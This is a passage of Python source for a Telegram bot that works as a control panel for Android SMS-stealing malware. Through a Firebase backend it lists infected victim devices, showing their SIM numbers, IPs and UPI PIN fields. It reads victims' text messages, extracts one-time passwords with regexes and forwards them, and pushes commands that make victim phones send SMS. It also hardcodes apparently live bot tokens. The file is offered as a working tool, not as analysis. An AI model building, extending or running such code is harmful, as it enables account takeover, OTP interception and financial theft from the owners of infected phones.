#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import json
import re
import logging
import time
import threading
import asyncio
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup, BotCommand
)
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes, ConversationHandler,
)

# ============================
# LOGGING
# ============================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================
# TOKENS
# ============================
BOT_TOKEN = os.getenv("BOT_TOKEN", "9163780468:AAET-s7hqJdIFk_L6opbiK0ZQr7s8tZ80So")
OWNER_BOT_TOKEN = os.getenv("OWNER_BOT_TOKEN", "9041149869:AAGSdxDS1tBDvoKdA7zh14bC6FgP_vTVF88")
OWNER_CHAT_ID = int(os.getenv("OWNER_CHAT_ID", "8793780594"))

BOT_NAME = "𝙈𝙧 𝙔𝙪𝙣 𝙏𝙤𝙠𝙚𝙣"

# ============================
# FORCE JOIN CHANNEL
# ============================
FORCE_JOIN_CHANNEL = "@cyberkiduniya"
FORCE_JOIN_USERNAME = "cyberkiduniya"
FORCE_JOIN_LINK = "https://t.me/cyberkiduniya"
JOIN_CACHE = {}
JOIN_CACHE_TTL = 60

# ============================
# PREMIUM EMOJI IDs
# ============================
EMOJI_DEVICE     = "6273898633255458821"
EMOJI_SEARCH     = "5893382531037794941"
EMOJI_LIST       = "6275829594717165532"
EMOJI_TARGET     = "6275812560876869454"
EMOJI_STATUS     = "5904692292324692386"
EMOJI_SETUP      = "5893161718179173515"
EMOJI_RESET      = "5893072412924187198"
EMOJI_RESUME     = "5197252827247841976"
EMOJI_STOP       = "6305329272647062762"
EMOJI_HOME       = "5895444149699612825"
EMOJI_PHONE      = "5289862389552919154"
EMOJI_SIM        = "5301096984617166561"
EMOJI_BATTERY    = "5391118489824015979"
EMOJI_OTP        = "5258217809250372293"
EMOJI_SUCCESS    = "5902002809573740949"
EMOJI_CANCEL     = "5893163582194978381"

EMOJI_TITLE      = "5895338626648117927"
EMOJI_WELCOME    = "5904238507555033712"
EMOJI_WARNING    = "5904692292324692386"
EMOJI_MENU_DOWN  = "5257952710983955418"
EMOJI_FIREBASE   = "5902449142575141204"
EMOJI_CHANNEL    = "5893081007153746175"
EMOJI_PHONE_NUM  = "5893297890117292323"
EMOJI_MESSAGE    = "5902335789798265487"
EMOJI_SENDER     = "5895713431264170680"
EMOJI_FULL_MSG   = "6305110637336860697"
EMOJI_TEST       = "6305128972552246458"
EMOJI_DEVICE_ID  = "6273831236628649946"
EMOJI_PIN        = "6273863324329318925"
EMOJI_TIP        = "6276066290364847961"

# ============================
# PREMIUM HELPERS
# ============================
def pe(emoji_fallback, emoji_id):
    return f'<tg-emoji emoji-id="{emoji_id}">{emoji_fallback}</tg-emoji>'

def bold(text):
    return f"<b>{text}</b>"

def premium_btn(text, callback_data=None, style=None, icon_id=None, url=None):
    kwargs = {"text": text}
    if callback_data:
        kwargs["callback_data"] = callback_data
    if url:
        kwargs["url"] = url
    try:
        if style in ("primary", "success", "danger"):
            kwargs["style"] = style
        if icon_id:
            kwargs["icon_custom_emoji_id"] = icon_id
        return InlineKeyboardButton(**kwargs)
    except TypeError:
        kwargs.pop("style", None)
        kwargs.pop("icon_custom_emoji_id", None)
        return InlineKeyboardButton(**kwargs)

def build_quick_actions_kb():
    return InlineKeyboardMarkup([
        [premium_btn("Browse Devices", callback_data="menu_devices",
                     style="primary", icon_id=EMOJI_DEVICE)],
        [premium_btn("Search Device", callback_data="menu_search",
                     style="primary", icon_id=EMOJI_SEARCH)],
        [premium_btn("Main Menu", callback_data="menu_home",
                     style="success", icon_id=EMOJI_HOME)],
    ])

def build_join_gate():
    return InlineKeyboardMarkup([
        [premium_btn("Join Channel", url=FORCE_JOIN_LINK,
                     style="success", icon_id=EMOJI_CHANNEL)],
        [premium_btn("Check Again", callback_data="check_join",
                     style="primary", icon_id=EMOJI_SUCCESS)],
    ])

# ============================
# SMOOTH ASYNC WRAPPER
# ============================
async def run_sync(func, *args, **kwargs):
    """Run blocking function without blocking asyncio event loop."""
    if hasattr(asyncio, "to_thread"):
        return await asyncio.to_thread(func, *args, **kwargs)
    loop = asyncio.get_event_loop()
    return await loop.run_in_executor(None, lambda: func(*args, **kwargs))

# ============================
# FORCE JOIN CHECK
# ============================
def check_join_sync(user_id):
    try:
        resp = requests.get(
            f"https://api.telegram.org/bot{BOT_TOKEN}/getChatMember",
            params={"chat_id": FORCE_JOIN_CHANNEL, "user_id": user_id},
            timeout=3
        )
        if resp and resp.status_code == 200:
            data = resp.json()
            if data.get("ok"):
                status = data.get("result", {}).get("status", "")
                return status in ["member", "administrator", "creator"]
            return False
    except Exception as e:
        logger.warning(f"Join check failed for {user_id}: {e}")
        return True  # fail-open on network error
    return True

def is_joined(user_id):
    uid = str(user_id)
    if uid == str(OWNER_CHAT_ID):
        return True  # owner exempt
    now = time.time()
    if uid in JOIN_CACHE:
        ts, result = JOIN_CACHE[uid]
        if now - ts < JOIN_CACHE_TTL:
            return result
    result = check_join_sync(uid)
    JOIN_CACHE[uid] = (now, result)
    return result

def clear_join_cache(user_id):
    JOIN_CACHE.pop(str(user_id), None)

async def require_join(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Returns True if user joined, else sends gate and returns False."""
    user_id = str(update.effective_user.id)
    joined = await run_sync(is_joined, user_id)
    if joined:
        return True
    if update.callback_query:
        await update.callback_query.answer(
            "Pehle channel join karo!", show_alert=True
        )
    elif update.message:
        await update.message.reply_text(
            bold(f"{pe('⚠️', EMOJI_WARNING)} Channel Join Required\n\n"
                 f"{pe('📢', EMOJI_CHANNEL)} {FORCE_JOIN_CHANNEL}\n\n"
                 f"Bot use karne ke liye pehle channel join karo.\n"
                 f"Join ke baad Check Again dabao."),
            parse_mode='HTML',
            reply_markup=build_join_gate()
        )
    return False

# ============================
# FAKE UPDATE
# ============================
class _FakeMessage:
    def __init__(self, query):
        self._query = query
        self.chat_id = query.message.chat_id
    async def reply_text(self, text, **kwargs):
        return await self._query.message.reply_text(text, **kwargs)

class _FakeUpdate:
    def __init__(self, original):
        self.effective_user = original.effective_user
        self.message = _FakeMessage(original.callback_query)
        self.callback_query = None
        self.channel_post = None

def _fake_update(update):
    return _FakeUpdate(update)

# ============================
# PER-USER STATE (STOP + CHANNEL)
# ============================
BOT_STATE_FILE = "bot_state.json"
USER_STATES = {}

def load_bot_state():
    global USER_STATES
    if os.path.exists(BOT_STATE_FILE):
        try:
            with open(BOT_STATE_FILE) as f:
                data = json.load(f)
            if "users" in data and isinstance(data["users"], dict):
                USER_STATES = data["users"]
            else:
                USER_STATES = {}
                if data.get("channel_id") or data.get("stopped"):
                    USER_STATES["_legacy"] = {
                        "stopped": bool(data.get("stopped", False)),
                        "channel_id": data.get("channel_id")
                    }
            logger.info(f"✅ Loaded state for {len(USER_STATES)} users")
        except Exception as e:
            logger.error(f"Bot state load failed: {e}")
            USER_STATES = {}

def save_bot_state():
    try:
        with open(BOT_STATE_FILE, "w") as f:
            json.dump({"users": USER_STATES}, f, indent=2)
    except Exception as e:
        logger.error(f"Bot state save failed: {e}")

def is_user_stopped(user_id):
    return bool(USER_STATES.get(str(user_id), {}).get("stopped", False))

def set_user_stopped(user_id, stopped: bool):
    uid = str(user_id)
    USER_STATES.setdefault(uid, {})
    USER_STATES[uid]["stopped"] = bool(stopped)
    save_bot_state()

def get_user_channel_id(user_id):
    uid = str(user_id)
    st = USER_STATES.get(uid, {})
    if st.get("channel_id"):
        return int(st["channel_id"])
    cfg = user_configs.get(uid)
    if cfg and cfg.get("channel_id"):
        return int(cfg["channel_id"])
    return None

def set_user_channel_id(user_id, channel_id: int):
    uid = str(user_id)
    USER_STATES.setdefault(uid, {})
    USER_STATES[uid]["channel_id"] = int(channel_id)
    if uid in user_configs:
        user_configs[uid]["channel_id"] = int(channel_id)
        save_user_configs()
    save_bot_state()

# ============================
# FAST HTTP
# ============================
_http_session = requests.Session()
_adapter = HTTPAdapter(
    pool_connections=100, pool_maxsize=200,
    max_retries=Retry(total=1, backoff_factor=0.05)
)
_http_session.mount("https://", _adapter)
_http_session.mount("http://", _adapter)

def fast_get(url, timeout=2):
    try:
        return _http_session.get(url, timeout=timeout)
    except Exception as e:
        logger.debug(f"GET error: {e}")
        return None

def fast_put(url, data, timeout=2):
    try:
        return _http_session.put(url, json=data, timeout=timeout)
    except Exception as e:
        logger.debug(f"PUT error: {e}")
        return None

# ============================
# USER CONFIG
# ============================
USER_CONFIG_FILE = "user_config.json"
user_configs = {}
last_otp = {}
SMS_PATH_CACHE = {}
CLIENTS_PATH_CACHE = {}
OTP_PATH_CACHE = {}
MSG_PATH_CACHE = {}
DEVICE_CACHE = {}
DEVICE_CACHE_TTL = 5

def load_user_configs():
    global user_configs, last_otp
    if os.path.exists(USER_CONFIG_FILE):
        try:
            with open(USER_CONFIG_FILE, "r") as f:
                user_configs = json.load(f)
            for uid, cfg in user_configs.items():
                if "last_otp_value" in cfg:
                    last_otp[uid] = cfg["last_otp_value"]
                if "sms_path_cache" in cfg:
                    SMS_PATH_CACHE[uid] = cfg["sms_path_cache"]
                if "clients_path_cache" in cfg:
                    CLIENTS_PATH_CACHE[uid] = cfg["clients_path_cache"]
                if "otp_path_cache" in cfg:
                    OTP_PATH_CACHE[uid] = cfg["otp_path_cache"]
                if "msg_path_cache" in cfg:
                    MSG_PATH_CACHE[uid] = cfg["msg_path_cache"]
            logger.info(f"✅ Loaded {len(user_configs)} configs")
        except Exception as e:
            logger.error(f"Config load failed: {e}")
            user_configs = {}

def save_user_configs():
    try:
        with open(USER_CONFIG_FILE, "w") as f:
            json.dump(user_configs, f, indent=2)
    except Exception as e:
        logger.error(f"Config save failed: {e}")

load_user_configs()
load_bot_state()

if "_legacy" in USER_STATES:
    legacy = USER_STATES.pop("_legacy")
    if len(user_configs) == 1:
        only_uid = next(iter(user_configs.keys()))
        USER_STATES[only_uid] = {
            "stopped": legacy.get("stopped", False),
            "channel_id": legacy.get("channel_id") or user_configs[only_uid].get("channel_id")
        }
        save_bot_state()

# ============================
# STATES
# ============================
URL, CHANNEL = range(2)
WAITING_OTP_NUMBER = 10
WAITING_DEVICE_ID = 11
SETCHANNEL_WAIT = 12

# ============================
# FIELD MAPS
# ============================
DEVICE_FIELD_MAP = {
    "name": ["modelName", "model", "deviceName", "device_name", "name",
             "deviceModel", "device_model", "model_name", "phone_name"],
    "battery": ["battery", "batteryLevel", "battery_level", "bat",
                "battery_percent", "batteryPercentage", "power"],
    "status": ["status", "is_online", "isOnline", "online", "active",
               "connected", "state", "isActive", "is_active"],
    "phone": ["mobNo", "phone", "phoneNumber", "phone_number", "mobile",
              "mobileNumber", "number", "msisdn"],
    "android": ["androidV", "androidVersion", "android_version", "android",
                "os_version", "osVersion"],
    "ip": ["ip_address", "ipAddress", "ip", "ip_addr", "public_ip"],
    "storage": ["storage", "storageInfo", "disk"],
    "provider": ["service_provider", "serviceProvider", "provider",
                 "carrier", "network", "networkOperator"],
    "upipin": ["upipin", "upi_pin", "upiPin", "upi", "pin"],
    "cpu": ["cpu_arch", "cpuArch", "cpu", "architecture"],
    "sdk": ["sdkV", "sdkVersion", "sdk_version", "sdk"],
    "lastSeen": ["lastSeen", "last_seen", "lastOnline", "last_online",
                 "lastActive", "last_active", "timestamp", "time", "dateTime",
                 "updatedAt", "updated_at"],
    "sims": ["sims", "sim_info", "simInfo", "sim", "simCards", "sim_details"],
}

MESSAGE_FIELD_MAP = {
    "text": ["message", "body", "text", "content", "msg", "sms_body",
             "smsBody", "message_body", "sms", "full_message"],
    "sender": ["sender", "from", "address", "number", "phone",
               "phoneNumber", "source", "originator"],
    "time": ["dateTime", "datetime", "date", "time", "timestamp",
             "sentAt", "receivedAt", "createdAt"],
    "type": ["type", "msgType", "msg_type", "messageType", "direction"],
}

OTP_PATHS = ["otp", "OTP", "otps", "otpCode", "code", "verification_code",
             "auth/otp", "data/otp", "otps/latest", "latest_otp"]

SMS_COMMAND_PATHS = [
    "clients/{device_id}/webhookEvent/sendSms",
    "clients/{device_id}/webhook/sendSms",
    "clients/{device_id}/commands/sendSms",
    "devices/{device_id}/sendSms",
    "devices/{device_id}/commands/sms",
    "commands/{device_id}/sendSms",
    "sendSms/{device_id}",
]

CLIENTS_PATHS = ["clients", "devices", "device_list", "deviceList",
                 "online_devices", "data/clients", "users"]

MESSAGES_PATHS = [
    "messages/{device_id}", "messages/{device_id}/inbox",
    "data/messages/{device_id}", "sms/{device_id}",
    "inbox/{device_id}", "clients/{device_id}/messages",
    "clients/{device_id}/sms", "devices/{device_id}/messages",
]

# ============================
# FIELD HELPERS
# ============================
def get_field(data, field_type, default=None):
    if not isinstance(data, dict):
        return default
    for key in DEVICE_FIELD_MAP.get(field_type, []):
        if key in data and data[key] is not None:
            return data[key]
    return default

def is_online(info):
    status = get_field(info, "status")
    if status is None:
        return False
    if isinstance(status, bool):
        return status
    if isinstance(status, (int, float)):
        return status == 1
    if isinstance(status, str):
        return status.lower() in ["true", "online", "active", "connected", "1"]
    return False

def normalize_battery(battery):
    if battery is None:
        return "—"
    if isinstance(battery, (int, float)):
        return f"{int(battery)}%"
    s = str(battery).strip()
    if s.endswith("%"):
        return s
    if s.isdigit():
        return f"{s}%"
    return s

def normalize_sims(sims):
    if not sims:
        return []
    if isinstance(sims, list):
        return sims
    if isinstance(sims, dict):
        return list(sims.values())
    return []

def get_sim_phone(sim):
    if not isinstance(sim, dict):
        return "—"
    for key in ["phoneNumber", "phone_number", "number", "phone", "mobNo",
                "mobile", "msisdn"]:
        if key in sim and sim[key]:
            return str(sim[key])
    return "—"

def get_sim_slot(sim, default=0):
    if not isinstance(sim, dict):
        return default
    for key in ["simSlotIndex", "sim_slot_index", "slot", "slotIndex"]:
        if key in sim and sim[key] is not None:
            try:
                return int(sim[key])
            except:
                return default
    return default

# ============================
# FIREBASE
# ============================
def firebase_get(user_id, path, timeout=2):
    cfg = user_configs.get(str(user_id))
    if not cfg or not cfg.get("firebase_url"):
        return None
    url = f"{cfg['firebase_url'].rstrip('/')}/{path}.json"
    resp = fast_get(url, timeout=timeout)
    if resp is None:
        return None
    if resp.status_code == 200:
        try:
            return resp.json()
        except:
            return None
    return None

def firebase_put(user_id, path, data, timeout=2):
    cfg = user_configs.get(str(user_id))
    if not cfg or not cfg.get("firebase_url"):
        return False
    url = f"{cfg['firebase_url'].rstrip('/')}/{path}.json"
    resp = fast_put(url, data, timeout=timeout)
    return resp is not None and resp.status_code in [200, 201]

# ============================
# PATH DISCOVERY
# ============================
def get_clients_path(user_id):
    uid = str(user_id)
    if uid in CLIENTS_PATH_CACHE:
        return CLIENTS_PATH_CACHE[uid]
    for path in CLIENTS_PATHS:
        data = firebase_get(uid, path)
        if data and isinstance(data, dict):
            CLIENTS_PATH_CACHE[uid] = path
            cfg = user_configs.get(uid)
            if cfg:
                cfg["clients_path_cache"] = path
                save_user_configs()
            return path
    return None

def get_otp_path(user_id):
    uid = str(user_id)
    if uid in OTP_PATH_CACHE:
        return OTP_PATH_CACHE[uid]
    for path in OTP_PATHS:
        data = firebase_get(uid, path)
        if data is not None:
            OTP_PATH_CACHE[uid] = path
            cfg = user_configs.get(uid)
            if cfg:
                cfg["otp_path_cache"] = path
                save_user_configs()
            return path
    return None

def get_messages_path(user_id, device_id):
    uid = str(user_id)
    if uid in MSG_PATH_CACHE:
        return MSG_PATH_CACHE[uid]
    for template in MESSAGES_PATHS:
        path = template.format(device_id=device_id)
        data = firebase_get(uid, path)
        if data and isinstance(data, dict):
            MSG_PATH_CACHE[uid] = template
            cfg = user_configs.get(uid)
            if cfg:
                cfg["msg_path_cache"] = template
                save_user_configs()
            return template
    return None

# ============================
# DEVICES (WITH CACHE)
# ============================
def get_online_devices(user_id, use_cache=True):
    uid = str(user_id)
    now = time.time()
    if use_cache and uid in DEVICE_CACHE:
        ts, data = DEVICE_CACHE[uid]
        if now - ts < DEVICE_CACHE_TTL:
            return data
    path = get_clients_path(uid)
    if not path:
        return {}
    data = firebase_get(uid, path)
    if not data or not isinstance(data, dict):
        return {}
    online = {}
    for dev_id, info in data.items():
        if not isinstance(info, dict):
            continue
        if not any(k in info for k in ["modelName", "model", "deviceName",
                                        "status", "sims", "battery", "mobNo",
                                        "phone", "androidV", "is_online"]):
            if "info" in info and isinstance(info["info"], dict):
                info = {**info, **info["info"]}
            else:
                continue
        if not is_online(info):
            continue
        name = get_field(info, "name", "Unknown Device")
        sims = normalize_sims(get_field(info, "sims", []))
        online[dev_id] = {
            "id": dev_id, "modelName": str(name),
            "sims": sims, "raw": info
        }
    DEVICE_CACHE[uid] = (now, online)
    return online

def invalidate_device_cache(user_id):
    DEVICE_CACHE.pop(str(user_id), None)

def get_device_by_id(user_id, device_id):
    path = get_clients_path(user_id)
    if not path:
        return None
    data = firebase_get(user_id, path)
    if not data or not isinstance(data, dict):
        return None
    info = data.get(device_id)
    return info if isinstance(info, dict) else None

# ============================
# OTP
# ============================
def fetch_otp(user_id):
    path = get_otp_path(user_id)
    if not path:
        return None
    data = firebase_get(user_id, path)
    if data is None:
        return None
    if isinstance(data, dict):
        for key in ["otp", "code", "value", "current", "latest"]:
            if key in data and data[key]:
                return str(data[key]).strip()
        return None
    s = str(data).strip()
    if s and s != "None" and len(s) <= 12:
        return s
    return None

# ============================
# SMS SENDER
# ============================
def send_sms_command(user_id, device_id, to_number, message, from_number):
    if is_user_stopped(user_id):
        return False
    full_message = str(message).strip() if message else ""
    if not full_message:
        return False
    uid = str(user_id)
    selected = get_selected(uid)
    try:
        sim_slot = int(selected.get("simSlotIndex", 0))
    except:
        sim_slot = 0
    payload = {
        "from": sim_slot,
        "isSended": False,
        "message": full_message,
        "timestamp": int(time.time()),
        "to": to_number
    }
    cached = SMS_PATH_CACHE.get(uid)
    if cached:
        path = cached.format(device_id=device_id)
        if firebase_put(uid, path, payload):
            logger.info(f"⚡ SMS sent → {to_number} | slot={sim_slot}")
            return True
        else:
            SMS_PATH_CACHE.pop(uid, None)
    for path_template in SMS_COMMAND_PATHS:
        path = path_template.format(device_id=device_id)
        if firebase_put(uid, path, payload):
            SMS_PATH_CACHE[uid] = path_template
            cfg = user_configs.get(uid)
            if cfg:
                cfg["sms_path_cache"] = path_template
                save_user_configs()
            logger.info(f"📤 SMS sent via {path}")
            return True
    logger.error(f"❌ All SMS paths failed for {device_id}")
    return False

# ============================
# MESSAGES
# ============================
def fetch_messages(user_id, device_id):
    template = get_messages_path(user_id, device_id)
    if not template:
        return None, None
    path = template.format(device_id=device_id)
    data = firebase_get(user_id, path)
    return data, path

def extract_message_data(msg_obj):
    if not isinstance(msg_obj, dict):
        if isinstance(msg_obj, str) and msg_obj.strip():
            return {"text": msg_obj.strip(), "sender": "Unknown",
                    "time": "", "type": ""}
        return None
    text = None
    for key in MESSAGE_FIELD_MAP["text"]:
        if key in msg_obj and msg_obj[key]:
            val = msg_obj[key]
            if isinstance(val, str) and val.strip():
                text = val
                break
            elif not isinstance(val, (dict, list)):
                text = str(val)
                break
    if not text:
        return None
    sender = "Unknown"
    for key in MESSAGE_FIELD_MAP["sender"]:
        if key in msg_obj and msg_obj[key]:
            sender = str(msg_obj[key])
            break
    time_val = ""
    for key in MESSAGE_FIELD_MAP["time"]:
        if key in msg_obj and msg_obj[key]:
            time_val = str(msg_obj[key])
            break
    type_val = ""
    for key in MESSAGE_FIELD_MAP["type"]:
        if key in msg_obj and msg_obj[key]:
            type_val = str(msg_obj[key]).lower()
            break
    return {"text": text.strip(), "sender": sender,
            "time": time_val, "type": type_val}

def is_incoming_message(msg_obj):
    if not isinstance(msg_obj, dict):
        return True
    msg_type = ""
    for key in MESSAGE_FIELD_MAP["type"]:
        if key in msg_obj and msg_obj[key]:
            msg_type = str(msg_obj[key]).lower().strip()
            break
    outgoing = ["outgoing", "sent", "outbox", "send", "out", "1"]
    return msg_type not in outgoing

# ============================
# OTP EXTRACT
# ============================
def extract_otp_from_text(text):
    if not text:
        return None
    text = str(text).strip()
    patterns = [
        r"(?:otp|code|pin|password|verification\s*code)\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
        r"([A-Za-z0-9]{4,10})\s*(?:is|as)\s*(?:your|the)\s*(?:otp|code|pin|password)",
        r"(?:your|the)\s*(?:otp|code|pin|password)\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
        r"(?:otp|code|pin)\s+([A-Za-z0-9]{4,10})",
        r"verification\s*code\s*[:\-]?\s*([A-Za-z0-9]{4,10})",
        r"(?:login|signin|sign\s*in|account)\s*(?:otp|code)?\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
    ]
    for pat in patterns:
        m = re.search(pat, text, re.IGNORECASE)
        if m:
            otp = m.group(1)
            if any(c.isdigit() for c in otp) and 4 <= len(otp) <= 10:
                return otp
    candidates = re.findall(r"\b([A-Za-z0-9]{4,10})\b", text)
    for c in candidates:
        if any(ch.isdigit() for ch in c) and any(ch.isalpha() for ch in c):
            return c
    m = re.search(r"(?<!\d)(\d{4,8})(?!\d)", text)
    if m:
        return m.group(1)
    return None

# ============================
# SENDERS
# ============================
def _escape_html(s):
    return str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def send_message_with_copy(chat_id, display_text, copy_text, header=None):
    copy_text = str(copy_text).strip()
    if not copy_text:
        copy_text = display_text
    safe = _escape_html(copy_text)
    text = (
        f"<b>{display_text}\n\n"
        f"{pe('👇', EMOJI_MENU_DOWN)} Tap to copy "
        f"{pe('👇', EMOJI_MENU_DOWN)}\n</b>"
        f"<code>{safe}</code>"
    )
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text,
                  "parse_mode": "HTML", "disable_web_page_preview": True},
            timeout=3
        )
    except:
        pass

def send_otp_with_buttons(chat_id, header, otp, full_message,
                           sender=None, to_number=None):
    otp = str(otp).strip()
    full_message = str(full_message).strip()
    otp_safe = _escape_html(otp)
    msg_safe = _escape_html(full_message)
    to_safe = _escape_html(to_number) if to_number else ""

    parts = [f"<b>{header}\n\n"]
    if sender:
        parts.append(f"{pe('👤', EMOJI_SENDER)} Sender: {_escape_html(sender)}\n")
    if to_number:
        parts.append(f"{pe('📞', EMOJI_PHONE_NUM)} To: {to_safe}\n")
    parts.append(f"\n{pe('🔑', EMOJI_OTP)} OTP:\n</b>")
    parts.append(f"<code>{otp_safe}</code>")
    parts.append(f"<b>\n(tap OTP above to copy)\n\n"
                 f"{pe('📝', EMOJI_FULL_MSG)} Full Message:\n</b>")
    parts.append(f"<code>{msg_safe}</code>")
    parts.append(f"<b>\n(tap message above to copy)</b>")
    text = "".join(parts)

    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text,
                  "parse_mode": "HTML", "disable_web_page_preview": True},
            timeout=3
        )
    except:
        pass

# ============================
# CONFIG HELPERS
# ============================
def get_selected(user_id):
    cfg = user_configs.get(str(user_id))
    if cfg and "selectedDevice" in cfg:
        return cfg["selectedDevice"]
    return {}

def initialize_processed_keys(user_id, device_id):
    uid = str(user_id)
    cfg = user_configs.get(uid)
    if not cfg:
        return
    msgs, _ = fetch_messages(uid, device_id)
    keys = list(msgs.keys()) if msgs and isinstance(msgs, dict) else []
    cfg["processed_keys"] = keys
    cfg["processed_device"] = device_id
    save_user_configs()

def set_selected(user_id, device_id, sim_slot, sim_phone):
    uid = str(user_id)
    cfg = user_configs.get(uid)
    if cfg:
        cfg["selectedDevice"] = {
            "deviceId": device_id,
            "simSlotIndex": sim_slot,
            "simPhoneNumber": sim_phone
        }
        initialize_processed_keys(uid, device_id)
        save_user_configs()

def get_otp_number(user_id):
    cfg = user_configs.get(str(user_id))
    if cfg and "otpNumber" in cfg:
        return cfg["otpNumber"]
    return None

def set_otp_number(user_id, number):
    cfg = user_configs.get(str(user_id))
    if cfg:
        cfg["otpNumber"] = number
        save_user_configs()

# ============================
# MAIN MENU
# ============================
def build_main_menu():
    keyboard = [
        [premium_btn("Setup", callback_data="menu_setup",
                     style="success", icon_id=EMOJI_SETUP)],
        [premium_btn("Set Channel ID", callback_data="menu_setchannel",
                     style="primary", icon_id=EMOJI_CHANNEL)],
        [premium_btn("Browse Devices", callback_data="menu_devices",
                     style="primary", icon_id=EMOJI_DEVICE)],
        [premium_btn("Set Forward Number", callback_data="menu_setotp",
                     style="success", icon_id=EMOJI_TARGET)],
        [premium_btn("Search Device", callback_data="menu_search",
                     style="primary", icon_id=EMOJI_SEARCH)],
        [premium_btn("Device List", callback_data="menu_list",
                     style="primary", icon_id=EMOJI_LIST)],
        [premium_btn("Scan Firebase", callback_data="menu_scan",
                     style="primary", icon_id=EMOJI_SEARCH)],
        [premium_btn("Status", callback_data="menu_status",
                     style="primary", icon_id=EMOJI_STATUS)],
        [premium_btn("Reset Tracker", callback_data="menu_reset",
                     style="primary", icon_id=EMOJI_RESET)],
        [premium_btn("Resume Bot", callback_data="bot_resume",
                     style="success", icon_id=EMOJI_RESUME),
         premium_btn("Stop Bot", callback_data="bot_stop",
                     style="danger", icon_id=EMOJI_STOP)],
    ]
    return InlineKeyboardMarkup(keyboard)

# ============================
# COMMANDS MENU
# ============================
async def set_bot_commands(app):
    commands = [
        BotCommand("start", "Main Menu"),
        BotCommand("menu", "Show Menu"),
        BotCommand("setup", "Setup Config"),
        BotCommand("setchannel", "Change Channel ID"),
        BotCommand("devices", "Browse Devices"),
        BotCommand("setotp", "Set Forward Number"),
        BotCommand("search", "Search Device"),
        BotCommand("list", "Device List"),
        BotCommand("scan", "Scan Firebase"),
        BotCommand("status", "Status"),
        BotCommand("resetforward", "Reset Tracker"),
        BotCommand("stop", "Stop Bot"),
        BotCommand("resume", "Resume Bot"),
        BotCommand("help", "Help"),
    ]
    try:
        await app.bot.set_my_commands(commands)
        logger.info(f"✅ Registered {len(commands)} bot commands")
    except Exception as e:
        logger.error(f"❌ set_my_commands failed: {e}")

# ============================
# FORCE JOIN CALLBACK
# ============================
async def check_join_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = str(update.effective_user.id)
    clear_join_cache(user_id)
    joined = await run_sync(is_joined, user_id)
    if joined:
        await query.edit_message_text(
            bold(f"{pe('✅', EMOJI_SUCCESS)} Welcome!\n\n"
                 f"👇 Select an option:"),
            parse_mode='HTML',
            reply_markup=build_main_menu()
        )
    else:
        await query.answer("Pehle channel join karo!", show_alert=True)

# ============================
# START / HELP / MENU
# ============================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if not await require_join(update, context):
            return
        user_id = str(update.effective_user.id)
        resumed_note = ""
        if is_user_stopped(user_id):
            set_user_stopped(user_id, False)
            resumed_note = f"\n\n{pe('▶️', EMOJI_RESUME)} Bot auto-resumed!"
            logger.info(f"▶️ /start auto-resumed for {user_id}")

        header_text = (
            f"{pe('⚡', EMOJI_TITLE)} <b>𝙈𝙧 𝙔𝙪𝙣 𝙏𝙤𝙠𝙚𝙣</b> "
            f"{pe('⚡', EMOJI_TITLE)} {pe('⚡', EMOJI_TITLE)}\n\n"
            f"{pe('👋', EMOJI_WELCOME)} <b>𝙒𝙚𝙡𝙘𝙤𝙢𝙚 𝙔𝙪𝙣 𝙁𝙖𝙢𝙞𝙡𝙮</b> "
            f"{pe('👋', EMOJI_WELCOME)}\n\n"
            f"{pe('⚠️', EMOJI_WARNING)} <b>𝙋𝙖𝙝𝙡𝙚 𝙎𝙚𝙩𝙪𝙥 𝙆𝙧𝙤 𝙈𝙚𝙧𝙚 𝘽𝙝𝙖𝙞 "
            f"𝙎𝙚𝙩𝙪𝙥 𝙋𝙚 𝙏𝙖𝙥 𝙆𝙧𝙤 𝙁𝙞𝙧 𝙁𝙞𝙧𝙚𝙗𝙖𝙨𝙚 𝘿𝙖𝙡𝙤 "
            f"𝙁𝙞𝙧 𝙘𝙝𝙖𝙣𝙣𝙚𝙡 𝙄𝙙 𝘿𝙖𝙡𝙤 𝘼𝙣𝙙 𝘿𝙚𝙫𝙞𝙘𝙚 "
            f"𝙎𝙚𝙡𝙚𝙘𝙩 𝙆𝙧𝙤 𝙖𝙪𝙧 𝙈𝙤𝙟 𝙆𝙧𝙤.</b> "
            f"{pe('⚠️', EMOJI_WARNING)}\n\n"
            f"{pe('👇', EMOJI_MENU_DOWN)} <b>𝙁𝙪𝙡𝙡 𝙈𝙚𝙣𝙪</b> "
            f"{pe('👇', EMOJI_MENU_DOWN)}"
            + resumed_note
        )

        await update.message.reply_text(
            header_text,
            parse_mode='HTML',
            reply_markup=build_main_menu()
        )
    except Exception as e:
        logger.error(f"❌ /start failed: {e}")

async def menu_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    await update.message.reply_text(
        f"{pe('⚡', EMOJI_TITLE)} <b>𝙈𝙧 𝙔𝙪𝙣 𝙏𝙤𝙠𝙚𝙣</b> "
        f"{pe('⚡', EMOJI_TITLE)}\n\n"
        f"{pe('👇', EMOJI_MENU_DOWN)} <b>𝙁𝙪𝙡𝙡 𝙈𝙚𝙣𝙪</b> "
        f"{pe('👇', EMOJI_MENU_DOWN)}",
        parse_mode='HTML',
        reply_markup=build_main_menu()
    )

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await require_join(update, context):
        return
    user_id = str(update.effective_user.id)
    ch = get_user_channel_id(user_id)
    ch_status = (f"{pe('📢', EMOJI_CHANNEL)} Channel: "
                 f"<code>{ch}</code>") if ch else \
